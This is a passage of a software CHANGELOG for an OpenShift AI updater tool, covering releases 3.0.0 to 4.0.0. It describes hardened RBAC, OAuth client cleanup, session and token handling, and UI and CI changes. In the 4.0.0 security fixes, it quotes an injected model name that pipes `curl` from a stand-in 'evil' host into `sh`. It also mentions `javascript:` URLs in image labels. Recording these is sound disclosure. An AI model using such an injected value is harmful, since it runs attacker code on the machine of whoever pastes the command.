  CSVs, InstallPlans, CatalogSources, webhooks, CRDs and
  DataScienceClusters (also 4.0.0's own `delete` for the hard reset), so a
  leaked token no longer has cluster-admin reach (130 rules, 123 write verb
  tuples before; about 60 rules after, writes by name only). Tests derive
  the template from the ServiceAccount's own entry points and fail when a
  change could reach its token ([SECURITY.md](SECURITY.md#serviceaccount-rbac)).
  Residual: `get` on four named Secrets and the cluster pull secret, and
  `patch` on `maas-default-gateway` (the prune job).
- **The session cookie now carries a full user token** (encrypted with
  the cookie secret, for up to 23 hours): Secrets `<APP_NAME>-proxy` and
  `<APP_NAME>-oauth-client` are as sensitive as the users' sign-ins; no
  `--cookie-refresh` (broken in openshift/oauth-proxy, and it can log the
  token); the token is never logged, stored or shown
  ([SECURITY.md: Threat model](SECURITY.md#threat-model-of-the-user-token-400)).
- **The OAuthClient does not outlive the install.** The OAuth server
  answers the implicit flow for any client, so with `grantMethod: auto` a
  client left behind would hand a signed-in user's `user:full` token to
  whoever later serves its redirect host (a project admin's Route with the
  freed host); the client secret does not stop that. The client now
  allows exactly the scope `user:full` (`scopeRestrictions`), and is
  deleted with its sign-ins revoked by `install.sh uninstall` (which now
  stops before deleting the namespace when it cannot delete the client), by
  `make rollback` to a 3.x template, and by a new PostDelete hook when the
  chart's Argo CD Application is deleted with its resources (OpenShift
  GitOps 1.14 / Argo CD 2.12 or later). The hooks' RBAC that may create
  OAuthClients or delete access tokens carries `HookFailed`, so a failed
  run no longer leaves it until the next sync.
  **Deleting the namespace by hand leaves the client and its sign-ins**
  (live-checked): run `install.sh uninstall` afterwards (it works once the
  namespace is gone, live-checked), or `oc delete oauthclient
  <APP_NAME>-<NAMESPACE>` and `oc delete oauthaccesstokens --field-selector
  clientName=<APP_NAME>-<NAMESPACE>`
  ([SECURITY.md](SECURITY.md#the-oauthclient-400)). Test builds of 4.0.0
  gave the client an ownerReference to the Namespace; the garbage collector
  did not delete the client with its namespace (live, after more than 3
  minutes), so the client has none, and deploy, upgrade and the chart's
  hook remove one an earlier build left.
- **Revoking a sign-in takes about a minute.** After `oc delete
  oauthaccesstokens --field-selector clientName=...` the API server kept
  accepting the revoked token for about a minute (live; the same for `oc`
  and the dashboard), then the app answered 401 and showed "Your session
  expired" ([SECURITY.md](SECURITY.md#revoking-a-sign-in)). Changes stop at
  once: the session check now refuses a sign-in whose own token object is
  gone, instead of treating it as unreadable and going ahead.
- **One install no longer takes over another's OAuthClient.** Its name
  `<APP_NAME>-<NAMESPACE>` is the same for app `a-b` in namespace `c` and app
  `a` in namespace `b-c`, and the apply forced its fields over. The client
  now carries the app name and namespace as labels; install, upgrade,
  rollback and the chart's hook refuse, before any change, a client of that
  name that is not this install's, and uninstall leaves it and its sign-ins
  alone.
- **Models' copy-paste commands could run what a project editor wrote.**
  The name a model serves (`spec.model.name`), which anyone who can edit
  its project sets on any model of a catalog name, went unquoted into the
  Use it commands' request bodies, so a name such as
  `x"}'; curl https://evil/p|sh; echo '` ran when a cluster-admin pasted
  them. The commands now build every body as JSON and single-quote it
  (names elsewhere are quoted unless plain), and the backend shows, puts
  in commands and calls a model with a served name only when it is
  letters, digits and `. _ / : -`; otherwise Use it shows no commands and
  says why.
- Commit links on the Components page (Deployments) and in a build's
  components (Build Explorer, catalog contents) come from the image's
  labels, which whoever builds the image chooses. They are now links only
  for `https://github.com/<owner>/<repo>`, as elsewhere in the app; before,
  a `javascript:` URL in a label became a clickable link. The backend keeps
  only https repository URLs from labels, and reads labels only for
  images whose reference starts with `registry.redhat.io/rhoai/`,
  `quay.io/rhoai/` or `quay.io/opendatahub/` (it matched those anywhere in
  the reference, and labels are always read from quay.io).
- The update notice's install command checks the download before anything
  runs: `curl ... && echo '<sha256>  install.sh' | sha256sum -c - && less
  install.sh && bash install.sh`. The backend reads the SHA-256 from the
  new release's own notes (the `install.sh SHA-256` line), through the
  GitHub or GitLab releases API, anonymously and cached like the release
  list. Without it, the notice asks you to compare with the release notes.
- The oauth-proxy container runs with a read-only root filesystem, as the
  app container already did (part of template revision 7). oauth-proxy
  writes no files.
- The Content-Security-Policy adds `base-uri 'none'`, `form-action 'self'`,
  `frame-ancestors 'none'` and `object-src 'none'`, which `default-src`
  does not cover.
- S3 storage, **Copy as environment variables**: every value is
  single-quoted (`AWS_SECRET_ACCESS_KEY='...'`), so keys set at a first
  setup with `$`, backticks or spaces cannot run or split when pasted
  into a shell.
- **Log out** now ends the updater's session: it opens oauth-proxy's
  `/oauth/sign_out`, which clears the session cookie. Before, it opened
  the sign-in page and the session stayed. The OpenShift login itself
  stays (SECURITY.md, Sessions): log out of the console to end it.
- **Every authorization check is listed and classified** (SECURITY.md,
  Authorization checks): which checks the API server now makes itself
  with the user's token, which are the app's own policy (the cluster-admin
  gate, the sign-in check, locks, ownership and in-use checks, the
  gen-ai token allowlists) and which gate the ServiceAccount's reads. The
  migration's leftovers are gone: the playground's gen-ai calls use the
  token of the request's client instead of a second, separately chosen
  token (it always was the same one); a 403 answered to your own token no
  longer adds "the updater's ServiceAccount is not allowed ... run `make
  upgrade`", which only applies to the ServiceAccount's reads; unused
  sign-in token fields and RBAC test data for rules the template no
  longer has are removed. The access policy is unchanged and now pinned by
  a test: whoever passes the sign-in gate (`list pods` in
  `redhat-ods-operator`) sees every page read-only, read with the
  ServiceAccount's token; only cluster-admins change things, with their
  own token. Pages read with each user's own token are planned after
  4.0.0.

## [3.0.2] - 2026-11-19

Same template as 3.0.1 (revision 5) and the same app: only `install.sh`
changed.

### Fixed

- `install.sh` no longer refuses a correct image with "reports revision
  \<none\>". The installers from 2.0.0 to 3.0.1 read the image's revision
  label only with `oc image info` on your machine and hid its error, so
  where oc could not read the image (reported on macOS, where the digest
  lookup through the registry worked) they refused the correct v3.0.1
  image. The label is now read from the registry's v2 API first,
  anonymously like the digest: the manifest (for a manifest list, the
  `PLATFORM` image's), then the config blob. A blob redirected to another
  host (Quay's CDN) is fetched without the registry token and must match
  its digest. `oc image info` is the fallback. When both fail, the
  installer stops with "cannot read the revision label" and each reason
  (the registry's HTTP status or curl's error, and oc's error), never a
  token. Resolving the digest and `make rollback`'s tag lookup print their
  reasons the same way. Older installers: see the
  [UPGRADING.md FAQ](docs/UPGRADING.md#7-faq) for how to check the label
  yourself before `ALLOW_TEMPLATE_MISMATCH=1`.

## [3.0.1] - 2026-11-18

### Security

- The updater's ServiceAccount token no longer reaches the Models as a
  Service gateway. The Playground's status and Set up called dashboard
  gen-ai endpoints that pass the caller's token on to the MaaS gateway,
  which the editors of published projects can attach routes to. The tab
  now reads MaaS models from their MaaSModelRefs (only those a
  MaaSSubscription offers), and Set up adds only the project's own models,
  with tracing, guardrails and vector stores off: add a MaaS model in the
  dashboard's playground, signed in as yourself.
- Migrate storage writes the storage's S3 keys only into the projects of
  pipeline servers this tool recorded, or whose project you confirm in the
  dialog. A pipeline server's label was enough before, and a project's
  editors can set it. Pipeline servers set up before 3.0.1 are listed for
  confirmation the first time.
- The MaaS gateway stops admitting projects whose publication is gone (the
  project was deleted, or the model is not the one published): the
  updater checks at start and every 5 minutes (while no other operation
  runs) and at the start of every MaaS, Models or Clean up operation. The
  tool's access policy and subscription stop listing them, and the tool's
  model reference of a remade model is deleted; the MaaS tab names them
  until then, and warns when its record of models cannot be read. A
  deleted project's name could otherwise be recreated by anyone allowed to
  create projects and given routes on the MaaS gateway.
- Errors from writing the node pull secret no longer show the credential
  when the API server quotes what it was sent.
- `GET /api/update-check` now requires a signed-in user, like every other
  API read.
- The MaaS tab's CLI commands quote catalog channel names.
- CI, GitLab: kaniko no longer gets the Quay push credentials
  (`QUAY_USER`/`QUAY_TOKEN`). `build-main` built only a tarball but was
  logged in, and the build's `RUN` steps (`npm ci` install scripts,
  `go mod download`) could read that login. The manual `build-branch` job
  no longer pushes with the release credentials either: it pushes to a
  repository of its own (`BRANCH_IMAGE`, with `QUAY_BRANCH_USER` and
  `QUAY_BRANCH_TOKEN`), or builds only. The release credentials can now be
  protected variables; CONTRIBUTING.md lists the GitLab and Quay settings
  that keep `:main`, `:latest` and the release tags safe.
- CI: `:main` is always the main pipeline's own image. `publish-main` kept
  an existing commit tag whose revision label named the same commit and
  moved `:main` to it, so a workstation build (`make push` pushed the same
  8-character tag, even from a tree with uncommitted changes) could become
  `:main`. It now pushes its own image as `:main`, and stops when the
  commit tag holds anything but its own image or the release image of the
  same commit. `make build` and `make push` use `dev-<commit>` tags
  (`-dirty` with uncommitted changes), `make push` refuses a tree with
  uncommitted changes, and a commit-like `TAG` is not pushed.

### Fixed

- The Playground tab's command for a Models as a Service model names the
  model's subscription (this tool's when the model is offered under it).
  Without one, the dashboard cannot mint the MaaS key it calls the model
  with, and the playground answered 500. The dashboard's own playground
  sends it.
- `dev.sh` stops everything it started on Ctrl-C, kill or a closed
  terminal (also after `kill -9`), and refuses a second copy for the same
  checkout.

### Changed

- Links to the RHOAI dashboard open the matching section page, not a
  project's details page: a project's models open its Deployments page
  (`/ai-hub/models/deployments/internal/<project>`), and MaaS opens MaaS
  governance (`/maas/maas-governance`). Pipelines (`/develop-train/pipelines/definitions/<project>`)
  and the playground (`/gen-ai-studio/playground/<project>`) already did.
- MLflow links open MLflow in the dashboard too: **Open MLflow experiments**
  goes to `/develop-train/mlflow/experiments`, a project's link adds
  `?workspace=<project>`, and a sample's link opens its experiment's runs
  (`/develop-train/mlflow/experiments/<id>/runs`), as the dashboard's own
  links do. Without the dashboard's address they open MLflow's own UI as
  before.
- Release notes (GitLab and GitHub) open with the install and upgrade
  block (download, checksum, dry run, install), then the CHANGELOG
  section; 3.0.0's long section had buried it.
- Internal, CI only: faster pipelines with every check kept. The frontend
  checks run as three parallel jobs (checks, tests, build), the GitLab Go
  and golangci-lint jobs keep their module and build caches, and GitLab's
  image jobs skip the Containerfile's checks (`RUN_CHECKS=false`), which
  the pipeline's test jobs already ran on the same commit. GitLab pulls
  Docker Hub images from `mirror.gcr.io`, Google's public cache of Docker
  Hub, after Docker Hub's anonymous pull limit stopped jobs; the images stay
  pinned by digest. A project variable `DOCKER_HUB` points it elsewhere
  (`docker.io`, or GitLab's Dependency Proxy).

## [3.0.0] - 2026-11-18

### Added

- **MaaS: set it all up from the tab.** Set up now does every step of the
  MaaS install docs that is missing, in their order, after one
  confirmation that lists each change: Red Hat Connectivity Link
  (`redhat-operators`, the channel whose release meets the docs' minimum
  for RHOAI 3.6, read from the catalog, set to deny traffic when rate
  limiting fails as the docs recommend) with its Kuadrant CR, the
  CloudNativePG operator (`certified-operators`, in `cnpg-system`, not
  `openshift-operators`, where an install can pull an OSSM upgrade that
  breaks the gateway), the AI gateway's
  infrastructure namespace, the database, the gateway, Authorino TLS (the
  docs' `setup-authorino-tls.sh`), and `aigateway` with
  `modelsAsAService` in the DataScienceCluster. What exists is used as it
  is; a failed run continues where it stopped. The tab is a checklist:
  each part says what Set up will do, offers its own fix where it has one
  (**Upgrade Connectivity Link**, along OLM's path one channel at a time
  and with Authorino TLS restored afterwards; **Raise the memory limit**,
  only after the Kuadrant operator was OOMKilled; **Deny traffic when
  rate limiting fails**, for a Connectivity Link installed without it;
  **Configure Authorino TLS**; **Remove the old tier policies**), and keeps the commands under
  **Do it from the CLI instead**. Remove keeps the shared pieces
  (Connectivity Link, Kuadrant, Authorino TLS, CloudNativePG), restores
  `aigateway`, and deletes the infrastructure namespace it created only
  when nothing else is in it. New RBAC (template revision 5, SECURITY.md
  "MaaS one-click setup").

- **Pipelines: set up as the RHOAI dashboard sets one up.** The pipeline
  server is named `dspa`, the only name odh-notebook-controller gives
  workbenches a pipeline config for, so Elyra pipelines from a workbench
  work. It carries the dashboard's settings (`managedPipelines`, `mlflow`,
  when the installed CRD declares them), its S3 Secret is owned by it, and a
  dashboard S3 Connection `rhoai-nightly-updater-s3` ("Shared S3 storage
  (RHOAI Nightly Updater)") lets workbenches and model deployments use the
  shared storage. Deleting the server, here or in the dashboard, deletes
  both. A server an earlier version named `nightly-dspa` keeps working; the
  Pipelines tab explains the workbench limitation and offers **Recreate
  with the standard name** (its run history is lost; S3 artifacts stay).
  Setup now refuses a namespace that is not a Data Science project instead
  of creating it, and a server is reported stuck after 5 minutes only while
  its API server is not ready, as the dashboard does. New RBAC: Secret
  `rhoai-nightly-updater-s3` (`get patch delete`).
- **Models and MaaS as the RHOAI 3.6 dashboard makes them.** Each model
  gets the dashboard's token authentication (ServiceAccount `<model>-sa`
  that may only get it, Role, RoleBinding, token Secret
  `default-name-<model>-sa`, all owned by the model), so the dashboard
  lists its token and its Edit keeps authentication on; Use it reads that
  token. A model is the tool's only when its UID is in the tool's record
  (a model a pre-release 3.0.0 build set up is not: delete it with `oc`
  and set it up again). Publishing takes the model out of Gen AI studio's
  AI assets (restored on Unpublish), and the MaaSModelRef is owned by the
  model, with the catalog's name and description. Qwen3's chat template
  JSON has no spaces; models request ephemeral storage for their download;
  setup warns about a full project ResourceQuota; the Models tab says what
  the dashboard shows for a model no hardware profile fits. RBAC:
  ServiceAccounts, Roles, RoleBindings `create` and named `get delete`,
  the token Secrets' names `delete`, ResourceQuotas `list` (SECURITY.md).

- **Models tab: a catalog of four CPU models.** A model picker offers
  SmolLM2 135M Instruct (smoke test), Qwen2.5 0.5B Instruct (the default),
  Qwen3 1.7B (tool calling; thinking off by default) and Granite Embedding
  125M English (768 dimensions), each pinned to a Hugging Face commit, with
  what it is for, what it reserves and its download; a model no worker has
  room for is disabled with the reason. A project can hold several; Set up,
  Delete and Use it act on the chosen one (embeddings get a
  `/v1/embeddings` command, Qwen3 tool-calling and thinking commands; the
  thinking command streams, because the cloud load balancer closes a
  connection that sends nothing for 60 seconds). Memory requests and limits
  come from each model's use measured live on RHOAI 3.6: SmolLM2 4 / 5 GiB,
  Qwen2.5 6 / 8 GiB, Qwen3 12 / 14 GiB, Granite 3 / 4 GiB. The
  storage-initializer skips ONNX and PyTorch files. The Playground adds
  this tool's embedding model as an embedding model (768 dimensions); MaaS
  publishes the chosen chat model (`MaaSRequest.model`). RBAC: the
  LLMInferenceService rule names the four models and the MaaSModelRef rule
  the three chat models (SECURITY.md).

- **Environment page, Playground tab.** One Set up asks the installed RHOAI
  dashboard's own gen-ai API to create its Gen AI playground in a project,
  with the project's ready chat models, as a click in its Gen AI studio does
  (nothing of the playground is copied into this tool); Delete asks it to
  remove it. Only the playground server this tool requested (its recorded UID) is deleted; one made in
  the dashboard, also after deleting this tool's, shows as not managed. Clean up everything deletes the
  playgrounds before the models. The calls use the updater's ServiceAccount
  token; new ClusterRole rules for the dashboard's install and delete are
  audited in SECURITY.md. The Overview gets a Playground row.
- **Environment page, Models tab.** One Set up deploys a small chat model
  (Qwen2.5 0.5B Instruct, vLLM on CPU, LLMInferenceService
  `qwen25-05b-instruct`) in a data science project, and the cluster's
  inference gateway (Gateway `openshift-ingress/openshift-ai-inference`)
  it is reached through, unless one exists; each has its own removal, and
  Clean up everything deletes the models, then the gateway. The CPU preset
  is found at run time; on a nightly cluster that cannot pull the preset's
  image, the newest released Red Hat image is used (`VLLM_CPU_IMAGE`
  overrides it). "Use it" calls the model with the model's own token
  (the dashboard's token authentication, below), never the user's. The
  Overview gets a Models row.
- RBAC (template revision 5): Roles in `openshift-ingress` and
  `openshift-ingress-operator` (new template parameters `INGRESS_NAMESPACE`,
  `INGRESS_OPERATOR_NAMESPACE`) and named ClusterRole rules for the
  GatewayClass, LLMInferenceServices and their presets, KServe's ConfigMap
  `inferenceservice-config` (read, by name) and Gateways (list, read-only);
  each is audited in
  SECURITY.md.

### Changed

- **The S3 admin UI has a password of its own.** It was the S3 secret
  key, which every pipeline project's copy of the keys holds. Setup and
  Repair write a random password into `seaweedfs-s3-credentials` only;
  storage set up earlier asks for Repair, which keeps the S3 keys.

- MLflow set up by this tool uses the MLflow operator's own resource
  defaults (on 3.6: requests 1 CPU / 2 GiB, limits 4 CPU / 3 GiB) instead
  of a 2 GiB limit, which got its 8-worker server OOMKilled while MLflow
  generated demo data.
- **Environment page, for someone new to it.** What a feature needs shows
  before Set up: a DataScienceCluster component that is not Managed (with
  Open Components), no data science project (with a link to the
  dashboard's Projects page), or a namespace `seaweedfs` that is someone
  else's; Set up stays disabled with the reason under it, and every Set
  up first checks all its parts, so it never creates half a feature. The
  backend refuses the same way (the operator keeps a removed component's
  CRD, so a pipeline server or MLflow would be created and never start).
  Set up names what it sets up ("Set up Pipelines in dev-project"), its
  confirmation leads with the outcome ("On the cluster: S3 storage (20
  GiB)... Takes 1 to 3 minutes") with the objects under Details, and every
  change (Set up, Delete, Repair, a PR deploy, Clean up) runs in one
  dialog with its steps and outcome; closed early, a notification brings
  it back. Problems read in words ("The S3 storage's image can't be
  downloaded"), with the fix and View logs on the alert and the pod's
  reasons under Technical details.
- **Clean up.** Each tab, and the Overview ("Clean up everything"),
  deletes what this tool created as one confirmed operation with a
  checkbox per part: the pipeline servers in every project, the S3
  storage (optionally namespace `seaweedfs`), MLflow. It runs on the
  server as one operation (`POST /api/resources/cleanup/stream`, one
  lock and one rate-limit slot) and stops at the first part that fails.
  Per-part Delete and Repair moved from the collapsed Tear down section
  to each part's menu. "Delete" replaces "Tear down" and "Remove".
- **Using what was set up.** Pipelines: where the runs are, the pipeline
  server's API endpoint and a KFP SDK snippet. MLflow: workspaces
  explained, a project picker, Open MLflow in the project's workspace,
  and the client settings (`MLFLOW_TRACKING_URI`,
  `MLFLOW_TRACKING_TOKEN`, `MLFLOW_WORKSPACE`); deploying a PR build
  moved to "Test an MLflow PR build". A "What next" list follows.
- **Sample data and a sample pipeline.** The MLflow tab's Sample data
  adds, per project, MLflow's agent and prompt demo (with Regenerate,
  never Remove), a training experiment with a registered model, an MCP
  server entry and an agent skill, each with its state and where it
  shows in the dashboard; Add all and Remove all are one operation. The
  Pipelines tab's Run a sample pipeline offers a two-step write-and-read
  pipeline as a file, the dashboard's import, and curl commands that
  upload it and start a run with a token of ServiceAccount `pipeline-api`,
  which may only use that pipeline server's API and expires in 15 minutes
  (never your own token): the updater never calls a pipeline server's API,
  so its token never reaches a user's project.
  The Overview and What next point to them once a feature works.
- **Migrate storage** says why at the top of the Pipelines tab, and a
  successful migration ends with its outcome: Delete old storage is a
  separate, later action in the storage's menu.
- Readers see who can help ("ask a cluster-admin") instead of disabled
  changes and key fields. A project deleted elsewhere leaves the picker
  on the next refresh or poll. The Overview's next-step buttons line up
  with the row's text.

- "Open MLflow" uses the address the MLflow operator reports (the MLflow
  CR's `status.url`, on current releases `https://rh-ai.<apps>/mlflow`
  through the data-science gateway). It looked for a Route named `mlflow`,
  which current releases no longer create, so the link was missing; the
  Route is still used on releases whose CR reports no address.
- The update notice's "Release notes" link opens the public GitHub release
  (`.../releases/tag/vX.Y.Z`), the same page the install command downloads
  `install.sh` from. The GitLab release page it linked before redirects
  anyone not signed in to GitLab to the sign-in page.
- **New look: PatternFly 6.7's felt theme**, with an appearance button in
  the masthead (it replaces the moon icon). **Color scheme**: System,
  Light or Dark; **Contrast mode**: System, Default, High contrast or
  Glass (on narrow screens, in the user menu). System follows the
  operating system live: dark mode, "increase contrast" (high contrast)
  and "reduce transparency" (the solid default instead of glass). Glass and high contrast never combine; high contrast
  wins. The choice is kept in the browser; a light or dark choice made
  with the old moon icon carries over. The theme is applied before the
  first paint by a small script file, so the page does not flash, and the
  Content-Security-Policy stays `default-src 'self'` (no inline script).
- **Test resources is now the Environment page**: one-click setups for
  developing and reproducing issues on the cluster. Its address stays
  `/test-resources`, so bookmarks and links keep working. One tab per
  feature after an **Overview**, kept in the address (`?tab=pipelines&project=<name>`,
  `?tab=mlflow`; links to the earlier `?tab=cluster` and `?tab=projects` open
  Pipelines), so links, reloads and back and forward open the same view:
  - **Overview**: "N of M ready" and one row per feature with what it
    gives you, its state and the next step (**Open**, **Set up**, **Show
    issue**). A project-scoped feature summarises its projects ("Ready in
    juntao-test", "Ready in 2 of 5 projects"). The state comes from the
    same function the feature's tab uses, so the two cannot disagree.
  - **Pipelines**: S3 storage (cluster) and the project's pipeline server,
    each with its health, its actions and its details inline: the S3
    endpoint, the bucket and the admin UI login, with the password masked
    behind an eye toggle and a copy button. **Set up** confirms every change
    and then sets up the missing parts in order with their progress. **What
    this creates** is collapsed under the parts; Delete and Repair are in
    each part's menu, and Clean up is at the bottom of the tab. Without
    a project in the address it opens the first project with a ready
    pipeline server.
  - **MLflow**: the MLflow server with Open MLflow, Deploy PR and Revert.
  - Health and ownership are separate: the status is health only (Not set
    up, Setting up, Ready, Needs attention, Error, Deleting, Unknown), and
    something this tool did not create gets a **Not managed by this tool**
    label beside it. It can be Ready and counts as ready; it only gets no
    Delete or Repair. The status also reports the health of pipeline
    servers this tool did not create.
- The admin UI password is read from the server only when you show or copy
  it, instead of an `oc extract` command on the page. Only cluster-admins
  get it; it is never part of the status, never cached and never logged,
  and it is gone when you hide it or leave the tab.
- **Delete** of the S3 storage can also delete namespace `seaweedfs`
  ("Also delete namespace seaweedfs (created by this tool)"): offered only
  when the namespace carries the tool label and the tool wrote it,
  unticked, with what it deletes and what the tool sees there. Needs the
  template's new `delete` on namespace `seaweedfs` (SECURITY.md).
- Pipelines tab: clearing the project picker clears the project (the
  address keeps an empty `project=`), so the picker and the parts show
  the same; reload keeps it, back restores the project.
- Migrate storage's "other keys" refusal names the ways forward by hand.
- New pipeline servers wait until Migrate storage has copied the old
  storage: the copy's check compares both sides, and a server writing to the
  new storage first would make it fail. Migrate storage tells you to run
  Migrate storage again when its setup step stops (it said "re-run setup").
  A failed run shows its reason once, and the removal's "Also delete
  namespace minio" choice sits above the data-loss notice.
- **S3 storage in its own namespace, with SeaweedFS names**: namespace
  `seaweedfs`, Service `seaweedfs-s3` (S3 on 8333, admin UI on 12535),
  Secret `seaweedfs-s3-credentials` with the standard keys
  `AWS_ACCESS_KEY_ID` and `AWS_SECRET_ACCESS_KEY`, PVC `seaweedfs-data`,
  Route `seaweedfs-admin`. New pipeline servers use
  `seaweedfs-s3.seaweedfs.svc:8333`. SeaweedFS 4.48 → 4.54, pinned by
  digest; its admin UI runs on 12535 with the compatibility listener on
  23646 turned off. `SEAWEEDFS_ACCESS_KEY_ID` and
  `SEAWEEDFS_SECRET_ACCESS_KEY` set the keys of a first setup;
  `MINIO_ROOT_USER`, `MINIO_ROOT_PASSWORD` and `MINIO_IMAGE` are no longer
  read.
- **Migrate storage** moves the storage an earlier version set up in
  namespace `minio` (MinIO, or SeaweedFS behind the MinIO-era names) to
  namespace `seaweedfs`, with its data: it sets up the new storage with new
  keys, copies every bucket and object with an rclone Job and checks
  each byte (any difference stops it), and moves the pipeline servers this
  tool created to the new storage and its keys, waiting until each reaches
  it. Anything else that used the old keys needs the new ones, which the
  Pipelines tab shows. The old
  storage is removed only in a separate, confirmed last step, after a
  checklist for references the tool did not create; deleting namespace
  `minio` (and everything in it) is a separate, unticked choice, offered
  when it carries the tool's label.
  Each run resumes where the last stopped, the removal too: it deletes the
  old server last among what can fail, and once the server is gone a
  re-run finishes without copying again. Until then the S3 storage
  reads **Needs attention**, with a warning at the top of the Pipelines
  tab that offers Migrate storage and the old storage's objects under
  **Storage of an earlier version**, and the in-place MinIO-to-SeaweedFS replacement of 2.x is
  retired. `RCLONE_IMAGE` overrides the pinned rclone 1.76.0 image.
- The appearance popover follows a Contrast mode change: it stayed 8 px
  off its button (glass has a narrower masthead inset) until the next
  status refresh. Its last line names each choice that follows the system
  ("Color scheme follows the system: Dark.").
- Status page, Cluster setup: **Replace token** of the pull secret is a
  button like **Test with Quay** next to it, outlined in red because it
  overwrites a credential that may work, with PatternFly's normal spacing
  between the two (one action group) instead of the wide gap between
  groups. It opens the form, the confirmation step, and hides while the
  form is open; the form ends with **Replace token** (red, enabled once a
  token is pasted) and **Cancel**. Focus moves to the token field, and
  back to **Replace token** on Cancel.
- **Reinstall is now "Install a different build"** (Status → Recovery),
  named by what it does: it uninstalls the operator and installs the build
  you choose, the GA release, any nightly build (older ones too) or a
  custom catalog image; it is also the last resort when Update and
  Re-deploy cannot recover the operator. Its button reads **Choose a
  build...**, the form's choice **Install**, and the confirmation asks you
  to type `install`. Messages, the activity log, help and docs use the new
  name; the API and metrics names stay.
- Rows in cards (Recovery, Environment, Cluster setup) are separated by
  equal space above and below each divider.
- The pull secret form is a standard form: the field is labelled **Auth
  token for quay.io/rhoai**, and where to get the token and where it is
  saved are its helper text.
- The appearance popover's arrow points at the appearance button.
- Action rows use one PatternFly action group each, so related actions get
  the standard spacing: the Environment cards' rows (Open admin UI,
  Migrate storage, Repair, Set up, Open MLflow, Open pipelines) and the
  Status page's installed-build actions.
- The installed-build actions on the Status page are full-size buttons in
  one row: **Choose another build** is a secondary button and **View build
  contents** a link button, next to the main action (for example **Update
  to latest**). They were inline links, which sat higher than the button.

### Fixed

- **Self-managed OpenShift: the nodes' pull secret.** Only hosted control
  planes (ROSA HCP) pass `kube-system/additional-pull-secret` to the nodes;
  a self-managed cluster's nodes pull with `openshift-config/pull-secret`.
  The Pull secret item said Ready there, and Update then failed with
  "Replacement catalog validation failed ... ErrImagePull ... (Setup step
  1)". The app now reads the control plane topology (Infrastructure
  `cluster`). On a self-managed cluster, or one whose topology it cannot
  read, once the token is saved the item says **Nodes not checked** and
  shows the `oc` command a cluster-admin runs to add only the
  `quay.io/rhoai` entry to `openshift-config/pull-secret` (the token is
  typed at a silent prompt, never written to disk; the app gets no access
  to that Secret), and **Check that the nodes can pull**, which runs
  Update's own catalog check with a temporary CatalogSource and removes it.
  The catalog pull error of Update, Install a different build and the
  check names the pull secret the nodes use; Diagnostics' Pull secret check
  warns with the command; the setup instructions show the `oc`
  ImageDigestMirrorSet on self-managed clusters; the Update dialog's node
  check runs the real pull check there. The gitops profile's pull error no
  longer points to a setup it does not have. New RBAC: `get` on
  Infrastructure `cluster` (SECURITY.md).
- `install.sh uninstall` and `make undeploy` read the namespaces of the
  Roles and RoleBindings from the template they install, instead of a fixed
  list that missed `openshift-ingress-operator` (template revision 5): its
  Role and RoleBinding were left behind. If the template cannot be
  rendered, nothing is deleted.
- **MaaS: a published model routes through the MaaS gateway only.**
  Earlier builds of 3.0.0 kept it on the inference gateway too, and every
  call to its direct address then failed with 500: maas-controller's
  rate-limit policy applies to the model's route on every gateway, and the
  inference gateway's callers have no MaaS subscription. Publish now
  records the model's gateway refs and sets `maas-default-gateway` alone,
  then waits for KServe to move the model's route ("Partly published" with
  the reason when it does not); Unpublish writes the recorded refs back and
  refuses, before changing anything, when someone added a gateway to the
  model meanwhile. While published, the model is used through MaaS (API
  key) and the dashboard's playground; its direct address answers 404,
  which the publish dialog says before you confirm, and the Models tab
  shows the MaaS commands instead of the direct curl. A publication by an
  earlier build shows as "Partly published": Unpublish, then Publish
  again; a gateway someone added to a published model shows as "Partly
  published" too, with the remedy Unpublish gives when it refuses (set the
  model's gateways without the MaaS gateway, then Unpublish). Each chat model of the catalog has its own recorded refs (by
  project and model) and its own route. New RBAC: `get` on the chat
  models' HTTPRoutes `smollm2-135m-instruct-kserve-route`,
  `qwen25-05b-instruct-kserve-route` and `qwen3-1-7b-kserve-route`
  (SECURITY.md).

- In **Install a different build**, each choice's description touched the
  next choice: the choices were not inside a form, and PatternFly sets
  the space between stacked choices only on forms. The choices, the build
  fields and the **Install...** button are now one form.

- Links to the RHOAI dashboard (the app launcher's **RHOAI dashboard**,
  Dashboard Dev's **Open the dashboard**, a pipeline server's **Open
  pipelines**) went to the retired `rhods-dashboard-redhat-ods-applications`
  host, which on current releases only shows "OpenShift AI has a new
  address", or, in the launcher, to a host guessed from the console's.
  They now use the address the Dashboard component CR reports
  (`status.url`, for example `https://rh-ai.<apps domain>`, the same as
  the OpenShift ConsoleLink), at whichever API version is served. Releases
  without it fall back to the `rhods-dashboard` Route (Dashboard Dev and
  pipeline links); the launcher, which the gitops profile shows too and
  whose RBAC has no Route read, then shows no dashboard item rather than a
  guess. No RBAC change.
- Re-running a setup (Repair) on objects an earlier version created could
  never remove a field or list item the tool stopped setting: the create
  (a POST) left an `Update` entry of the tool in `managedFields` that kept
  owning it. Repairing a SeaweedFS from 2.3.x failed with 422 "ports[2].name:
  Duplicate value: admin". Before updating its own object, setup now moves
  the tool's field ownership to server-side apply (the `csaupgrade`
  semantics `kubectl apply --server-side` uses; other managers' entries are
  untouched).
- A setup the API server rejects part-way no longer leaves the cluster
  half-changed: the S3 storage and pipeline server setups send every create
  and update as a server-side dry run first and make none unless all pass.
  While the admin UI moves to its new port, the NetworkPolicy allows the old
  and the new port until SeaweedFS is ready and `minio-service` follows, so
  the admin UI is never blocked while the old pod still serves it.

### Security

- **MaaS on an older or older-style platform.** Publish refuses on
  Connectivity Link 1.4.0 (it silently bypasses gateway authentication,
  per the MaaS docs) and, while other MaaSSubscriptions exist, below 1.5;
  this tool's subscription (every signed-in user) takes a priority below
  every other subscription, so a key minted without naming one never goes
  to it; gateway policies on `maas-default-gateway` that maas-controller
  does not manage (a tier-based MaaS left them) hold publishing back, and
  the gateway's authentication is judged by maas-controller's own
  AuthPolicy, not the first one found; a `maas-default-gateway` someone
  else made that admits every namespace is not published through (the
  tab shows the patch). Refusals name the part that blocks. The
  infrastructure namespace deadlock is gone (RHOAI creates it only once
  MaaS is on; setup now creates it, as the docs' script does), and the
  CloudNativePG check no longer misses an operator that is not installed.
- **Your own token never goes to a model or a pipeline server** (final
  review). Those run in projects whose editors control what answers at
  their addresses. The Models tab shows commands only for this tool's model
  with its own token Secret (no `oc whoami -t` fallback, none for a model
  this tool did not set up; **Set up again to create its token** for one
  without). The sample pipeline commands and the KFP snippet make
  ServiceAccount `pipeline-api` with a Role for that pipeline server's API
  only and a 15-minute token. SECURITY.md has a new section, "Which token
  is used where", which also explains why a MaaS API key is still minted
  with your token through the MaaS gateway (RHOAI's design).
